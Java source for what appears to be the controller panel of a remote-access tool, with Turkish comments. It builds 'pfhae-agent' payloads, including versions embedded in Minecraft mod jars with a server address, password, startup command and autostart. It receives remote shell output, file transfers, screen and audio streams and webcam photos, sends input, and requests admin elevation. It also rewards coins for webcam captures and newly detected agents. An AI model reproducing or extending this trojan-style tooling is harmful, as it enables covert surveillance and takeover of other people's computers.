                if (a != null && !a.isEmpty()) pb.command().add(a);
            }
            pb.directory(agentDir);
            pb.redirectErrorStream(true);
            // Tek dosya (exe) modunda çalışıyorsak betiklere gömülü runtime'ı ve
            // hazır runtime.zip/buildkit.zip'i bildir: jlink'i atlar, javac/jar'ı
            // gömülü runtime'dan bulur (kaynak ağacına/kurulu JDK'ya gerek kalmaz).
            File base = new File(System.getProperty("user.dir", ".")).getAbsoluteFile();
            if (new File(new File(base, "buildkit"), "agent").isDirectory()) {
                pb.environment().put("PFHAE_JAVA", new File(base, "runtime").getAbsolutePath());
                pb.environment().put("PFHAE_RUNTIME_ZIP", new File(base, "runtime.zip").getAbsolutePath());
                pb.environment().put("PFHAE_BUILDKIT_ZIP", new File(base, "buildkit.zip").getAbsolutePath());
            }
            ui.append("[build] " + bat + " çalışıyor (" + agentDir.getAbsolutePath() + ")...");
            logToFile("[build] " + bat + " çalıştırılıyor: " + pb.command());
            logToFile("[build] PFHAE_JAVA=" + pb.environment().getOrDefault("PFHAE_JAVA", "(yok)"));
            Process p = pb.start();
            new Thread(() -> {
                StringBuilder output = new StringBuilder();
                try (var r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                    String line;
                    while ((line = r.readLine()) != null) {
                        output.append(line).append('\n');
                        ui.append("  build> " + line);
                    }
                } catch (Exception e) {
                    ui.append("  build> okuma hatası: " + e.getMessage());
                }
                try {
                    boolean finished = p.waitFor(120, TimeUnit.SECONDS);
                    if (!finished) {
                        ui.append("Derleme zaman aşımı (120sn) — process öldürülüyor (" + bat + ").");
                        p.destroyForcibly();
                    }
                    int rc = finished ? p.exitValue() : -1;
                    boolean ok = rc == 0;
                    if (ok) {
                        ui.append(bat + " tamam.");
                    } else {
                        ui.append("Derleme HATA (" + bat + ") — çıkış kodu: " + rc);
                        if (output.length() > 0) {
                            String tail = output.toString().trim();
                            if (tail.length() > 800) tail = tail.substring(tail.length() - 800);
                            ui.append("  son çıkış:\n" + tail);
                        }
                    }
                    logToFile("[build] " + bat + " sonuç: rc=" + rc + "\n" + output);
                    if (ok && after != null) after.run();
                } catch (InterruptedException e) {
                    ui.append("build kesildi.");
                }
            }).start();
        } catch (Exception e) {
            ui.append("Build başlatılamadı (" + bat + "): " + e.getMessage());
            logToFile("[build] BAŞLATMA HATASI: " + e);
        }
    }

    /** Build hatalarını dosyaya yaz: WER dialogu UI'ı bloklasa bile hata kaydı kalır. */
    private static void logToFile(String msg) {
        try {
            Path logDir = Paths.get(System.getProperty("user.home", "."), ".pfhae");
            Files.createDirectories(logDir);
            Path logFile = logDir.resolve("build.log");
            Files.writeString(logFile,
                    java.time.Instant.now() + " " + msg + "\n",
                    java.nio.file.StandardOpenOption.CREATE,
                    java.nio.file.StandardOpenOption.APPEND);
        } catch (Exception ignored) {
        }
    }

    /** Jar dosyasının içine bir dosya gömer (Java ZipIO — jar.exe/tool gerektirmez).
     *  Büyük base64'lerde bile ZIP yapısını bozmaz. */
    static void embedFileInJar(Path jarPath, String entryName, byte[] content) throws IOException {
        Path tmp = jarPath.resolveSibling(jarPath.getFileName() + ".tmp");
        try (java.util.zip.ZipInputStream zis = new java.util.zip.ZipInputStream(Files.newInputStream(jarPath));
             java.util.zip.ZipOutputStream zos = new java.util.zip.ZipOutputStream(Files.newOutputStream(tmp))) {
            java.util.zip.ZipEntry e;
            boolean found = false;
            while ((e = zis.getNextEntry()) != null) {
                zos.putNextEntry(new java.util.zip.ZipEntry(e.getName()));
                if (!e.isDirectory()) {
                    zis.transferTo(zos);
                }
                zos.closeEntry();
                found = true;
            }
            zos.putNextEntry(new java.util.zip.ZipEntry(entryName));
            zos.write(content);
            zos.closeEntry();
        }
        Files.move(tmp, jarPath, java.nio.file.StandardCopyOption.REPLACE_EXISTING);
    }

    /**
     * Faz 4: Üretilen agent için Defender benzeri kontrol + dağıtım.
     * 1) Ham baytlarda düz-metin şifre sızıntısı taranır (kodlanmış hâli dışında
     *    şifre bulunmamalı — "şifre sızıntı taraması").
     * 2) SHA-256 imzaları (exe + jar) ve build bilgisiyle manifest üretilir.
     * 3) İsteğe bağlı hedef dizine agent klasörü manifest ile kopyalanır.
     */
    /**
     * Üretilen agent için Defender benzeri kontrol + dağıtım.
     * 1) Ham baytlarda düz-metin şifre sızıntısı taranır.
     * 2) SHA-256 imzaları (exe/jar/mc) ve build bilgisiyle manifest üretilir.
     * 3) İsteğe bağlı hedef dizine ürün kopyalanır.
     * EXE: paketli çalıştırılabilir. JAR: java -jar. MC: moda gömülü.
     */
    /**
     * Üretilen agent için Defender benzeri kontrol + dağıtım.
     * 1) Ham baytlarda düz-metin şifre sızıntısı taranır.
     * 2) SHA-256 imzaları ve build bilgisiyle manifest üretilir.
     * 3) İsteğe bağlı hedef dizine ürün kopyalanır.
     * EXE: paketli çalıştırılabilir. JAR: java -jar. MC: moda gömülü.
     */
    private void shipAgent(String pass, PanelUI.OutputKind kind, String modJarIn, String destDir,
                           String cfgJson, String startCmd, String startB64, String startB64Name) {
        File root = projectRoot();
        try {
            Path singleDir = new File(root, "agent").toPath().resolve("dist" + File.separator + "single");
            Path exe = singleDir.resolve("pfhae-agent.exe");
            Path jar = new File(root, "agent").toPath().resolve("dist" + File.separator + "agent.jar");
            String productName = "pfhae-agent";

            if (kind == PanelUI.OutputKind.MC) {
                if (modJarIn == null || modJarIn.isBlank()) {
                    ui.append("[güvenlik] mod jar seçilmedi — iptal.");
                    return;
                }
                Path modJp = Paths.get(modJarIn);
                McModEmbed.ModInfo info = McModEmbed.readInfo(modJp);
                String idOk = (info.id == null || info.id.isBlank() || "?".equals(info.id)) ? "mod" : info.id;
                String ver = (info.version == null || info.version.isBlank() || "?".equals(info.version)) ? "x"
                        : info.version;
                String mcCfg = "{\"enabled\":true,\"ws\":\"" + wsUrl + "\",\"pass\":\""
                        + CryptoUtil.encode(pass) + "\",\"id\":\"" + idOk + "-agent\""
                        + (startCmd == null || startCmd.isEmpty()
                            ? ""
                            : ",\"start\":\"" + escapeJson(startCmd) + "\"")
                        + (startB64 == null || startB64.isEmpty()
                            ? ""
                            : ",\"startb64\":\"" + escapeJson(startB64) + "\"")
                        + ",\"autostart\":\"" + escapeJson(Msg.get(Msg.parse(cfgJson), "autostart", "none"))
                        + "\"}";
                productName = idOk + "-agent";
                Path out = new File(root, "agent").toPath().resolve("dist").resolve(productName + "-" + ver + ".jar");
                McModEmbed.embed(modJp, jar, mcCfg, out);
                jar = out;
                ui.append("[mod] gömme tamam: " + out.getFileName()
                        + " (" + info.minecraft + " | " + McModEmbed.javaSuggestion(info.minecraft) + ")");
            }

            Map<String, Object> manifest = new LinkedHashMap<>();
            manifest.put("app", "pfhae-agent");
            manifest.put("built", java.time.Instant.now().toString());
            manifest.put("ws", wsUrl);

            if (kind != PanelUI.OutputKind.EXE) {
                if (!Files.exists(jar)) {
                    ui.append("[güvenlik] jar bulunamadı: " + jar);
                    return;
                }
                byte[] jb = Files.readAllBytes(jar);
                String scan = ShipGuard.scanPlaintext(pass, jb);
                manifest.put("secret_scan", scan);
                manifest.put("size", jb.length);
                String sha = ShipGuard.sha256(jb);
                manifest.put("sha256", sha);
                ui.append("[güvenlik] sızıntı taraması: " + scan);
                ui.append("[imza] sha256=" + sha);
                String mt = renderManifest("pfhae-agent", manifest);
                if (destDir != null && !destDir.isEmpty()) {
                    Files.createDirectories(Paths.get(destDir));
                    Files.copy(jar, Paths.get(destDir).resolve(jar.getFileName()),
                            StandardCopyOption.REPLACE_EXISTING);
                    Files.writeString(Paths.get(destDir).resolve(productName + ".manifest.txt"), mt,
                            StandardCharsets.UTF_8);
                    ui.append("[dağıtım] " + productName + " → " + destDir);
                } else {
                    ui.append("[dağıtım] hedef dizin verilmedi — ürün agent\\dist altında (" + jar.getFileName() + ").");
                }
                return;
            }

            // EXE: tek dosya (config jar'a gömülü; runtime exe içinde; jlink+launcher)
            if (!Files.exists(exe)) {
                ui.append("[güvenlik] tek dosya exe bulunamadı: " + exe);
                return;
            }
            byte[] exeBytes = Files.readAllBytes(exe);
            String scanE = ShipGuard.scanPlaintext(pass, exeBytes);
            manifest.put("secret_scan", scanE);
            manifest.put("exe_size", exeBytes.length);
            if (Files.exists(jar)) {
                manifest.put("jar_size", Files.size(jar));
                manifest.put("sha256_jar", ShipGuard.sha256(Files.readAllBytes(jar)));
            }
            String exeSha = ShipGuard.sha256(exeBytes);
            manifest.put("sha256_exe", exeSha);
            Path manifestFile = new File(root, "scripts").toPath().resolve("builds").resolve("pfhae-agent.manifest.txt");
            Files.createDirectories(manifestFile.getParent());
            Files.writeString(manifestFile, renderManifest("pfhae-agent", manifest), StandardCharsets.UTF_8);
            ui.append("[güvenlik] sızıntı taraması: " + scanE);
            ui.append("[imza] sha256(exe)=" + exeSha);
            ui.append("[imza] manifest: " + manifestFile.toAbsolutePath());
            if (destDir != null && !destDir.isEmpty()) {
                Files.createDirectories(Paths.get(destDir));
                Files.copy(exe, Paths.get(destDir).resolve("pfhae-agent.exe"),
                        StandardCopyOption.REPLACE_EXISTING);
                Files.writeString(Paths.get(destDir).resolve("pfhae-agent.manifest.txt"),
                        renderManifest("pfhae-agent", manifest), StandardCharsets.UTF_8);
                ui.append("[dağıtım] tek dosya agent → " + destDir + " (manifest ile)");
            } else {
                ui.append("[dağıtım] hedef dizin verilmedi — tek dosya agent\\dist\\single altında.");
            }
        } catch (Exception e) {
            ui.append("Dağıtım/güvenlik adımı hatası: " + e.getMessage());
        }
    }

    private String renderManifest(String app, Map<String, Object> m) {
        StringBuilder b = new StringBuilder(app + " manifest\n");
        for (Map.Entry<String, Object> e : m.entrySet()) {
            b.append(e.getKey()).append('=').append(e.getValue()).append('\n');
        }
        return b.toString();
    }

    private void writeAgentConfig(String cfg) {
        File root = projectRoot();
        try {
            Path distCfg = new File(root, "agent").toPath().resolve("dist").resolve("agent.json");
            Files.createDirectories(distCfg.getParent());
            Files.writeString(distCfg, cfg, StandardCharsets.UTF_8);
            ui.append("agent.json yazıldı: " + distCfg.toAbsolutePath());
        } catch (Exception e) {
            ui.append("agent.json yazılamadı (dist): " + e.getMessage());
        }
        try {
            Path appCfg = new File(root, "agent" + File.separator + "exe"
                    + File.separator + "pfhae-agent"
                    + File.separator + "app").toPath().resolve("agent.json");
            if (Files.exists(appCfg.getParent())) {
                Files.writeString(appCfg, cfg, StandardCharsets.UTF_8);
                ui.append("agent.json yazıldı: " + appCfg.toAbsolutePath());
            }
        } catch (Exception ignored) {
        }
    }

    // ---------- WS listener ----------

    private final StringBuilder textBuf = new StringBuilder();

    private final class Listener implements WebSocket.Listener {
        @Override
        public void onOpen(WebSocket webSocket) {
            lastRxMs = System.currentTimeMillis();
            webSocket.sendText(Msg.object(
                    "type", "handshake", "ver", 1,
                    "from", "panel", "role", "panel", "id", id,
                    "token", token, "group", System.getProperty("pfhae.group", "default"),
                    "acct", acctToken), true);
            WebSocket.Listener.super.onOpen(webSocket);
        }

        @Override
        public CompletionStage<?> onText(WebSocket webSocket, CharSequence data, boolean last) {
            lastRxMs = System.currentTimeMillis();
            // Büyük mesajlar (ör. şifreli canlı kare) ağ katmanında parçalanabilir;
            // parçaları birleştirip YALNIZCA son parçada işle, yoksa JSON kırılır.
            textBuf.append(data);
            if (last) {
                dispatch(textBuf.toString());
                textBuf.setLength(0);
            }
            return WebSocket.Listener.super.onText(webSocket, data, last);
        }

        @Override
        public CompletionStage<?> onPing(WebSocket webSocket, java.nio.ByteBuffer message) {
            lastRxMs = System.currentTimeMillis();
            return WebSocket.Listener.super.onPing(webSocket, message);
        }

        @Override
        public void onError(WebSocket webSocket, Throwable error) {
            if (wsRef.get() != null || connected) {
                ui.append("Bağlantı hatası: " + error.getMessage());
                scheduleReconnect();
            }
            WebSocket.Listener.super.onError(webSocket, error);
        }

        @Override
        public CompletionStage<?> onClose(WebSocket webSocket, int statusCode, String reason) {
            connected = false;
            control = false;
            e2eActive = false;
            e2eKey = null;
            targetAdmin = false;
            wsRef.set(null);
            wsOpenedAt = 0;
            lastRxMs = 0;
            autoReapproveTried = false;
            ui.setConnectionState(false);
            ui.append("Bağlantı kapandı.");
            scheduleReconnect();
            return WebSocket.Listener.super.onClose(webSocket, statusCode, reason);
        }
    }

    private void dispatch(String text) {
        Map<String, String> m = Msg.parse(text);
        String type = Msg.get(m, "type", "");
        if ("e_app".equals(type)) {
            if (e2eKey == null) {
                ui.append("E2E anahtarı yok — agent şifreli paket gönderdi. Önce 'onay' ile E2E el sıkışmasını tamamlayın.");
                return;
            }
            String inner = E2E.decrypt(e2eKey, Msg.get(m, "data", ""));
            if (inner == null) { ui.append("E2E çözümleme başarısız — paket atlandı."); return; }
            dispatch(inner);
            return;
        }
        switch (type) {
            case "handshake_ok" -> {
                connected = true;
                ui.setConnectionState(true);
                ui.append("Panel bağlı ve hazır.");
                maybeAutoReapprove();
            }
            case "handshake_denied" -> {
                String code = Msg.get(m, "code", "");
                String errMsg = Msg.get(m, "error", "");
                if ("FULL_BAN".equalsIgnoreCase(code) || errMsg.toLowerCase().contains("ban")) {
                    connected = false;
                    ui.setConnectionState(false);
                    ui.append("ERİŞİM ENGELLENDİ: IP adresiniz veya hesabınız KALICI OLARAK BANLANMIŞTIR (3 Hatalı Giriş Full Ban).");
                    SwingUtilities.invokeLater(() -> {
                        javax.swing.JOptionPane.showMessageDialog(null, "Erişim Engellendi!\n\n3 hatalı giriş denemesi nedeniyle IP adresiniz ve hesabınız kalıcı olarak banlanmıştır (Full Ban).", "ERİŞİM ENGELLENDİ (FULL BAN)", javax.swing.JOptionPane.ERROR_MESSAGE);
                        System.exit(0);
                    });
                } else if ("ACCT".equals(code)) {
                    connected = false;
                    ui.setConnectionState(false);
                    ui.append("Hesap oturumu yok/geçersiz — giriş gerekiyor.");
                    SwingUtilities.invokeLater(() -> ui.openAccountDialog());
                } else {
                    ui.append("TOKEN HATALI — bağlantı reddedildi.");
                }
            }
            case "keepalive" -> {
            }
            case "error" -> ui.append("[sunucu] " + Msg.get(m, "message", "?"));
            case "notify" -> ui.append("[notify] " + Msg.get(m, "message", ""));
            case "agent_list" -> handleAgentList(text);
            case "server_stat" -> ui.updateServer(m);
            case "server_log" -> ui.updateServerLog(Msg.get(m, "lines", ""));
            case "e_hello_r" -> handleE2eHelloR(m);
            case "e_auth_ok" -> onE2eAuthOk(m);
            case "approval_response" -> {
                boolean ok = "true".equals(Msg.get(m, "approved", "false"));
                control = ok;
                ui.append(ok ? "Agent ONAYLADI — kontrol devri aktif."
                        : "Agent REDDETTİ — yetki açılmadı.");
            }
            case "cmd_result" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                ui.append("--- komut sonucu (" + (ok ? "başarılı" : "hata") + ") ---");
                String out = Msg.get(m, "output", "");
                ui.append(out);
                ui.appendTerminal(out);
            }
            case "file_ack" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (ok) {
                    String path = Msg.get(m, "path", "");
                    ui.append("Dosya agent'a ulaştı: " + Msg.get(m, "name", "?")
                            + " (" + Msg.get(m, "size", "?") + " bayt)"
                            + (path.isEmpty() ? "" : " -> " + path));
                } else {
                    ui.append("Dosya HATASI: " + Msg.get(m, "error", "?"));
                }
            }
            case "file_data" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (!ok) {
                    pendingDownload = null;
                    ui.append("Dosya alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                String name = sanitize(Msg.get(m, "name", "file.bin"));
                String b64 = Msg.get(m, "data", "");
                try {
                    byte[] data = Base64.getDecoder().decode(b64);
                    Path target = (pendingDownload != null) ? pendingDownload
                            : downloads.resolve(name);
                    Files.write(target, data);
                    ui.append("Dosya kaydedildi: " + target.toAbsolutePath()
                            + " (" + data.length + " bayt)");
                } catch (Exception e) {
                    ui.append("Dosya kaydedilemedi: " + e.getMessage());
                } finally {
                    pendingDownload = null;
                }
            }
            case "screen_data" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (!ok) {
                    ui.append("Ekran alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                int sw = parseInt(Msg.get(m, "sw", "0"), 0);
                int sh = parseInt(Msg.get(m, "sh", "0"), 0);
                int mx = parseInt(Msg.get(m, "mx", "-1"), -1);
                int my = parseInt(Msg.get(m, "my", "-1"), -1);
                boolean blank = "true".equals(Msg.get(m, "blank", "false"));
                boolean headless = "true".equals(Msg.get(m, "headless", "false"));
                ui.showScreen(Msg.get(m, "data", ""), sw, sh, blank, headless, mx, my);
            }
            case "screen_stream" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) return;
                int sw = parseInt(Msg.get(m, "sw", "0"), 0);
                int sh = parseInt(Msg.get(m, "sh", "0"), 0);
                int mx = parseInt(Msg.get(m, "mx", "-1"), -1);
                int my = parseInt(Msg.get(m, "my", "-1"), -1);
                boolean blank = "true".equals(Msg.get(m, "blank", "false"));
                boolean headless = "true".equals(Msg.get(m, "headless", "false"));
                String data = Msg.get(m, "data", "");
                ui.showLiveFrame(data, sw, sh, blank, headless, mx, my);
                ui.showScreen(data, sw, sh, blank, headless, mx, my);
            }
            case "input_ack" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                String action = Msg.get(m, "action", "?");
                String detail = Msg.get(m, "detail", Msg.get(m, "error", ""));
                ui.append("[giriş:" + action + "] " + (ok ? detail : "HATA: " + detail));
            }
            case "monitor_list_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Monitör listesi alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                String raw = Msg.get(m, "monitors", "");
                java.util.List<String> names = new java.util.ArrayList<>();
                for (String e : raw.split(";")) {
                    if (!e.isEmpty()) names.add(e);
                }
                String current = Msg.get(m, "current", "0");
                ui.updateMonitors(names, current);
            }
            case "monitor_set_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Monitör değiştirilemedi: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.setMonitorSelected(Msg.get(m, "monitor", "0"));
            }
            case "audio_ack" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                String state = Msg.get(m, "state", "?");
                ui.setAudioState(ok && "on".equals(state));
            }
            case "live_adjust_ack" -> {
                if ("true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Canlı ayar güncellendi: " + Msg.get(m, "fps", "?") + "fps,"
                            + " kalite=" + Msg.get(m, "quality", "?"));
                }
            }
            case "audio_data" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) return;
                byte[] pcm = Base64.getDecoder().decode(Msg.get(m, "data", ""));
                ui.feedAudio(pcm);
            }
            case "fs_list_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Dosya sistemi hatası: " + Msg.get(m, "error", "?"));
                    ui.showFsError(Msg.get(m, "error", "?"));
                    return;
                }
                ui.showFs(Msg.get(m, "path", ""), Msg.get(m, "parent", ""), Msg.get(m, "entries", ""));
            }
            case "fs_places_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Hızlı yerler alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showFsPlaces(Msg.get(m, "places", ""));
            }
            case "fs_op_r" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                String path = Msg.get(m, "path", "");
                if (ok) {
                    ui.append("İşlem başarılı: " + path);
                    ui.refreshFsBrowser();
                } else {
                    ui.append("İşlem başarısız: " + Msg.get(m, "error", "?"));
                }
            }
            case "terminal_ack" -> {
                String tid = Msg.get(m, "id", "");
                if ("true".equals(Msg.get(m, "ok", "false"))) {
                    ui.onTerminalOpened(tid, Msg.get(m, "shell", "cmd"),
                            "true".equals(Msg.get(m, "admin", "false")));
                } else {
                    ui.onTerminalError(tid, Msg.get(m, "error", "bilinmeyen hata"));
                }
            }
            case "terminal_output" -> {
                String tid = Msg.get(m, "id", "");
                ui.onTerminalOutput(tid, Msg.get(m, "stream", "stdout"),
                        Msg.get(m, "data", ""));
            }
            case "admin_elevation_r" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                String status = Msg.get(m, "status", "");
                String detail = Msg.get(m, "detail", Msg.get(m, "error", ""));
                ui.append(ok
                        ? "YÜKSELTME " + status.toUpperCase() + " — " + detail
                        : "Yükseltme başarısız — " + detail);
                if (ok) reArmAfterElevation();
            }
            case "file_pull_ack" -> onPullAck(m);
            case "file_pull_chunk" -> onPullChunk(m);
            case "proc_list" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Görev listesi alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showProcs(Msg.get(m, "lines", ""));
            }
            case "device_list_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Aygıt listesi alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showDevices(Msg.get(m, "lines", ""));
            }
            case "cam_list_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Kamera listesi alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                java.util.List<String> camNames = new java.util.ArrayList<>();
                for (String e : Msg.get(m, "cameras", "").split("\n")) {
                    if (!e.isBlank()) camNames.add(e.trim());
                }
                ui.setCameras(camNames);
            }
            case "cam_stream" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Kamera: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showCameraFrame(Msg.get(m, "data", ""));
            }
            case "cam_photo_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Fotoğraf çekilemedi: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showCameraFrame(Msg.get(m, "data", ""));
                ui.append("Kamera fotoğrafı başarıyla alındı.");
                rewardPfe(20, "Kamera fotoğrafı");
            }
            case "live_throttle" -> {
                boolean active = "1".equals(Msg.get(m, "active", "0"));
                String status = Msg.get(m, "status", "ZORLANIYORUM");
                String load = Msg.get(m, "load", "");
                if (active) {
                    ui.append("Sunucu yük uyarısı: " + status + " (" + load + ") — canlı yayın otomatik kısıldı.");
                }
                ui.updateServerThrottle(active, load);
            }
            case "coin_balance" -> {
                long bal = Long.parseLong(Msg.get(m, "balance", "0"));
                memBalance = bal;
                saveAccount();
                if (ui != null) ui.onBalanceUpdated(memBalance);
                ui.append("Sunucu PfE Bakiyesi: " + bal + " PfE");
            }
            case "coin_market_stats" -> {
                ui.updateMarketStats(m);
            }
            case "agent_visibility_ok" -> {
                String agentId = Msg.get(m, "agent", "");
                boolean isPub = "1".equals(Msg.get(m, "is_public", "0"));
                Machine mc = machines.get(agentId);
                if (mc != null) {
                    mc.isPublic = isPub;
                    if (db.isOpen()) {
                        db.put("agent." + agentId + ".isPublic", isPub ? "1" : "0");
                        db.persist();
                    }
                    saveMachines();
                    ui.refreshMachineList();
                }
                ui.append("Görünürlük sunucu tarafından onaylandı: [" + agentId + "] -> " + (isPub ? "Herkese Açık (Public)" : "Özel (Hesaba Bağlı)"));
            }
            case "license_created" -> {
                String code = Msg.get(m, "code", "");
                String ag = Msg.get(m, "agentId", "");
                ui.append("Yeni Dijital Lisans Olusturuldu: [" + code + "] (Agent: " + ag + ")");
                rewardPfe(20, "Dijital lisans oluşturma");
            }
            case "license_claimed" -> {
                boolean ok = "1".equals(Msg.get(m, "ok", "0"));
                if (ok) {
                    String ag = Msg.get(m, "agent", "");
                    String code = Msg.get(m, "code", "");
                    ui.append("Dijital Lisans Hesaba Eklendi! [" + ag + "] lisans kodu: " + code);
                    rewardPfe(20, "Dijital lisans aktifleştirme");
                    refreshAgents();
                } else {
                    ui.append("Lisans etkinleştirme hatası: " + Msg.get(m, "error", "geçersiz kod"));
                }
            }
            case "agent_scan_r" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (!ok) {
                    ui.append("Tarama başarısız: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showAgentScanResults(Msg.get(m, "lines", ""), Msg.get(m, "self_pid", ""));
            }
            case "agent_kill_r" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (!ok) {
                    ui.append("İmha başarısız: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.append("İmha sonuçları:\n" + Msg.get(m, "results", ""));
            }
            default -> ui.append("[msg] " + text);
        }
    }

    /** Sunucudan gelen agent_list'i işler (makine kayıt defteri + çevrimiçi durum). */
    private void handleAgentList(String text) {
        List<String> ids = extractArray(text, "agents");
        // Yükseltme sonrası: hedef listede geri belirirse kullanıcıya net sinyal.
        if (elevReplacePending) {
            boolean nowHas = ids.contains(toAgent());
            if (nowHas && !lastListHadTarget) {
                ui.append("Yeni (yönetici) kopya listede — otomatik bağlantı sürüyor...");
            }
            lastListHadTarget = nowHas;
        }
        // önce hepsini çevrimdışı say; listedekileri yeniden çevrimiçi işaretle
        for (Machine mc : machines.values()) mc.online = false;
        // info: "id|host|ip|isPublic|owner;... "
        String info = "";
        try {
            int qi = text.indexOf("\"info\"");
            if (qi >= 0) {
                int ci = text.indexOf(':', qi);
                String rest = text.substring(ci + 1).trim();
                if (rest.startsWith("\"")) {
                    int q2 = rest.indexOf('"', 1);
                    info = rest.substring(1, q2 > 0 ? q2 : rest.length());
                }
            }
        } catch (Exception ignored) {
        }
        Map<String, String[]> infos = new LinkedHashMap<>();
        for (String entry : info.split(";")) {
            String[] p = entry.split("\\|", -1);
            if (p.length >= 1 && !p[0].isEmpty()) infos.put(p[0], p);
        }
        for (String id : ids) {
            String[] p = infos.get(id);
            String host = "?";
            String ip = "?";
            boolean isPub = false;
            String owner = "";
            String customName = "";
            if (p != null) {
                if (p.length >= 2) host = strOr(p[1]);
                if (p.length >= 3) ip = strOr(p[2]);
                if (p.length >= 4) isPub = "1".equals(p[3]);
                if (p.length >= 5) owner = strOr(p[4]);
                if (p.length >= 6) customName = strOr(p[5]);
            }
            Machine mc = machines.get(id);
            if (mc == null) {
                mc = new Machine(id, host, ip);
                machines.put(id, mc);
                rewardPfe(20, "Agent tespit edildi: " + id);
            }
            mc.host = host;
            mc.ip = ip;
            mc.isPublic = isPub;
            mc.owner = owner;
            if (!customName.isEmpty()) {
                mc.name = customName;
            }
            mc.online = true;
            mc.lastSeen = System.currentTimeMillis();
        }
        boolean listChanged = !agents.equals(ids);
        saveMachines();
        agents.clear();
        agents.addAll(ids);
        ui.refreshAgents(ids);
        ui.updateMachines(machines.values());
        if (listChanged) {
            ui.append("Bağlı agent'lar: " + (ids.isEmpty() ? "yok" : String.join(", ", ids)));
            SwingUtilities.invokeLater(this::maybeAutoReapprove);
        }
    }

    private static String strOr(String v) {
        return (v == null || v.isBlank() || "?".equals(v)) ? "—" : v;
    }

    /** "key":[...] dizisini düz metinden çıkarır. */
    private static List<String> extractArray(String json, String key) {
        List<String> out = new ArrayList<>();
        try {
            int idx = json.indexOf("\"" + key + "\"");
            if (idx < 0) return out;
            int br = json.indexOf('[', idx);
            if (br < 0) return out;
            int end = json.indexOf(']', br);
            if (end < 0) return out;
            String inner = json.substring(br + 1, end);
            for (String part : inner.split(",")) {
                String v = part.trim().replace("\"", "").trim();
                if (!v.isEmpty()) out.add(v);
            }
        } catch (Exception ignored) {
        }
        return out;
    }

    private static String sanitize(String name) {
        if (name == null || name.isEmpty()) return "file.bin";
        String n = name.replace('\\', '/');
        int i = n.lastIndexOf('/');
        return i >= 0 ? n.substring(i + 1) : n;
    }

    private static int parseInt(String s, int dflt) {
        try {
            return Integer.parseInt(s.trim());
        } catch (Exception e) {
            return dflt;
        }
    }

    private static String escapeJson(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder();
        for (char c : s.toCharArray()) {
            switch (c) {
                case '"' -> sb.append("\\\"");
                case '\\' -> sb.append("\\\\");
                case '\n' -> sb.append("\\n");
                case '\r' -> sb.append("\\r");
                case '\t' -> sb.append("\\t");
                default -> sb.append(c);
            }
        }
        return sb.toString();
    }

    public static void main(String[] args) {
        String url = null;
        String id = null;
        for (int i = 0; i < args.length; i++) {
            if (args[i].equals("--url") && i + 1 < args.length) url = args[++i];
            else if (args[i].equals("--id") && i + 1 < args.length) id = args[++i];
        }
        PanelMain app = new PanelMain(url, id);
        app.startKeepalive();
        app.startConnectionGuard();
        app.startAutoRefresher();
        app.ui.buildAndShow();
    }
}
